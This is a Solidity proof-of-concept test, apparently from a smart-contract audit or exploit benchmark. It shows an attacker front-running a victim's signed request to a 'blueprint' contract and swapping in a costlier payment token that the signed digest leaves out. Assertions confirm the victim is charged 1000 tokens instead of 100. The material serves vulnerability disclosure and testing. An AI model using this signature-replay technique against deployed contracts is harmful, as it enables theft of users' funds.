// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L05b2_r3 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    address internal attacker;
    uint256 internal constant COST1 = 100e18;
    uint256 internal constant COST2 = 1000e18;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        token2 = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST1);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), COST2);

        mockToken.mint(victim, COST1);
        token2.mint(victim, COST2);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), COST1);
        token2.approve(address(blueprint), COST2);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("sig_replay_victim_loss", COST2);
        _impact("fund_loss", COST2);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeToken2 = token2.balanceOf(victim);
        uint256 beforeToken1 = mockToken.balanceOf(victim);
        uint256 beforeFee = token2.balanceOf(blueprint.feeCollectionWalletAddress());

        // Attacker front-runs the victim's signed request, substituting tokenAddress
        // with the attacker-chosen token2 (not covered by the signed digest).
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(token2), sig
        );

        uint256 afterToken2 = token2.balanceOf(victim);
        uint256 afterToken1 = mockToken.balanceOf(victim);
        uint256 afterFee = token2.balanceOf(blueprint.feeCollectionWalletAddress());

        // Harm: victim was charged the attacker-chosen token, not the intended one.
        assertEq(beforeToken2 - afterToken2, COST2, "victim was not charged attacker-chosen token");
        assertEq(afterFee - beforeFee, COST2, "fee wallet did not receive attacker-chosen token");
        assertEq(beforeToken1, afterToken1, "victim's intended token should be untouched");
        // The agent/deployment request was created on the victim's behalf.
        assertTrue(blueprint.getLatestDeploymentRequestID(victim) != bytes32(0), "no deployment request created");
    }
}
